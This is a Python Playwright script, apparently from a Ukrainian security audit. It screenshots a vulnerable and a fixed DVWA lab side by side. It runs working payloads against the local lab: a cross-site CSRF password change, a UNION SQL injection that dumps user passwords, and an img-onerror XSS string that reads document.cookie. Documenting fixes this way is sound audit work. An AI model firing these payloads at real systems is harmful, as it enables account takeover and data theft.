"""Знімки екрана F1-F6 для звіту: ліворуч вразливий стенд (4280), праворуч -
виправлений (4281). Лише власний ізольований стенд на 127.0.0.1.
Запуск: python audit/screens.py   (потрібно: pip install playwright pillow;
python -m playwright install chromium)."""
import functools
import http.server
import sys
import threading
from pathlib import Path

from PIL import Image, ImageDraw, ImageFont
from playwright.sync_api import sync_playwright

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "tests"))
from conftest import FIXED, VULN, can_login, reset_db  # noqa: E402

HERE = Path(__file__).resolve().parent
OUT = HERE / "screens"
OUT.mkdir(exist_ok=True)
ATTACKER = "http://localhost:8016"          # інший сайт, ніж 127.0.0.1

# «сайт зловмисника» - статичний сервер каталогу audit/attacker
srv = http.server.ThreadingHTTPServer(
    ("127.0.0.1", 8016),
    functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(HERE / "attacker")))
threading.Thread(target=srv.serve_forever, daemon=True).start()

SHOW_COOKIES = """() => { const d = document.createElement('div');
  d.style.cssText = 'background:#fff3cd;border:2px solid #c90;padding:6px;margin:6px;font:14px monospace;word-break:break-all';
  d.textContent = 'document.cookie (видно з JavaScript): ' + (document.cookie || '<порожньо>');
  document.querySelector('#main_body').prepend(d); }"""
BANNER = """(t) => { const d = document.createElement('div');
  d.style.cssText = 'background:#e8f0fe;border:2px solid #36c;padding:6px;margin:6px;font:14px monospace;word-break:break-all';
  d.textContent = t; document.querySelector('#main_body').prepend(d); }"""
XSS = ("<img src=x onerror=\"document.querySelector('#main_body').insertAdjacentHTML('afterbegin',"
       "'<h2 style=color:red>XSS-16 виконано! cookie: '+document.cookie+'</h2>')\">")


def session_page(p, base):
    reset_db(base)
    ctx = p.chromium.launch().new_context(viewport={"width": 1000, "height": 700}, locale="uk-UA")
    pg = ctx.new_page()
    pg.goto(f"{base}/login.php")
    pg.fill("input[name=username]", "admin")
    pg.fill("input[name=password]", "password")
    ctx.add_cookies([{"name": "security", "value": "low", "url": base}])
    pg.click("input[name=Login]")
    pg.wait_for_load_state()
    return pg


def grab(pg, path):
    pg.locator("#main_body").screenshot(path=str(path))


def pair(name, title):
    a, b = Image.open(OUT / f"_{name}_vuln.png"), Image.open(OUT / f"_{name}_fixed.png")
    h = max(a.height, b.height)
    font = ImageFont.truetype("arial.ttf", 22) if sys.platform == "win32" else ImageFont.load_default()
    im = Image.new("RGB", (a.width + b.width + 30, h + 46), "white")
    dr = ImageDraw.Draw(im)
    dr.text((10, 10), "ДО: вразливий стенд :4280", fill=(170, 0, 0), font=font)
    dr.text((a.width + 30, 10), "ПІСЛЯ: виправлений стенд :4281", fill=(0, 120, 0), font=font)
    im.paste(a, (0, 46)); im.paste(b, (a.width + 30, 46))
    dr.line([(a.width + 15, 0), (a.width + 15, h + 46)], fill=(120, 120, 120), width=3)
    im.save(OUT / f"{name}.png")
    (OUT / f"_{name}_vuln.png").unlink(); (OUT / f"_{name}_fixed.png").unlink()
    print("screen", name, "-", title)


with sync_playwright() as p:
    for tag, base in (("vuln", VULN), ("fixed", FIXED)):
        port = base.rsplit(":", 1)[1]
        # F1: жертва (автентифікована) відкриває сторінку зловмисника на іншому сайті
        pg = session_page(p, base)
        pg.goto(f"{ATTACKER}/csrf_attack.html?target={port}")
        pg.wait_for_url(f"{base}/**")
        pg.wait_for_load_state()
        changed = can_login(base, "hacked16")
        if pg.locator("#main_body").count() == 0:   # редирект на login.php: cookie не надіслано
            pg.set_content(f"<div id=main_body style='font:15px Arial;padding:10px;width:760px'>"
                           f"<h3>Результат переходу зі сторінки {ATTACKER}/csrf_attack.html</h3>"
                           f"<p>Кінцевий URL: <code>{pg.url}</code></p>"
                           f"<p>Cookie сесії має SameSite=Strict, тому браузер НЕ надіслав його в "
                           f"міжсайтовому запиті: DVWA не впізнав користувача й перенаправив на вхід. "
                           f"Навіть за наявності cookie запит відхилило б відсутність анти-CSRF токена "
                           f"й поточного пароля (тест test_csrf_fixed_*).</p></div>")
        pg.evaluate(BANNER, f"Перехід ініційовано сторінкою {ATTACKER}/csrf_attack.html. "
                    f"Пароль admin змінено: {'ТАК' if changed else 'НІ'}")
        grab(pg, OUT / f"_F1_csrf_{tag}.png")
        # F2 + F3: значення dvwaSession і доступність cookie з JavaScript
        pg = session_page(p, base)
        pg.goto(f"{base}/vulnerabilities/weak_id/")
        vals = []
        for _ in range(4):
            pg.click("input[value=Generate]"); pg.wait_for_load_state()
            vals += [c["value"] for c in pg.context.cookies() if c["name"] == "dvwaSession"][-1:]
        pg.evaluate(BANNER, "Значення dvwaSession після 4 натискань «Generate»: " +
                    ", ".join(v if len(v) < 12 else v[:16] + "…" for v in vals))
        pg.evaluate(SHOW_COOKIES)
        grab(pg, OUT / f"_F2_weak_session_{tag}.png")
        # F4: UNION-ін'єкція
        pg.goto(f"{base}/vulnerabilities/sqli/?id=1%27+UNION+SELECT+user%2C+password+FROM+users+--+-&Submit=Submit")
        grab(pg, OUT / f"_F4_sqli_{tag}.png")
        # F5: відбите XSS із читанням cookie
        pg.goto(f"{base}/vulnerabilities/xss_r/?name=" + __import__("urllib.parse").parse.quote(XSS))
        pg.wait_for_timeout(300)
        grab(pg, OUT / f"_F5_xss_r_{tag}.png")
        # F6: збережене XSS
        pg.goto(f"{base}/vulnerabilities/xss_s/")
        pg.fill("input[name=txtName]", "rgr16")
        pg.evaluate("() => document.querySelector('textarea[name=mtxMessage]').removeAttribute('maxlength')")
        pg.fill("textarea[name=mtxMessage]", XSS)
        pg.click("input[name=btnSign]"); pg.wait_for_load_state()
        pg.goto(f"{base}/vulnerabilities/xss_s/"); pg.wait_for_timeout(300)
        grab(pg, OUT / f"_F6_xss_s_{tag}.png")
        reset_db(base)

    pair("F1_csrf", "CSRF зі сторінки зловмисника")
    pair("F2_weak_session", "dvwaSession і document.cookie")
    pair("F4_sqli", "UNION-ін'єкція")
    pair("F5_xss_r", "відбите XSS")
    pair("F6_xss_s", "збережене XSS")
srv.shutdown()
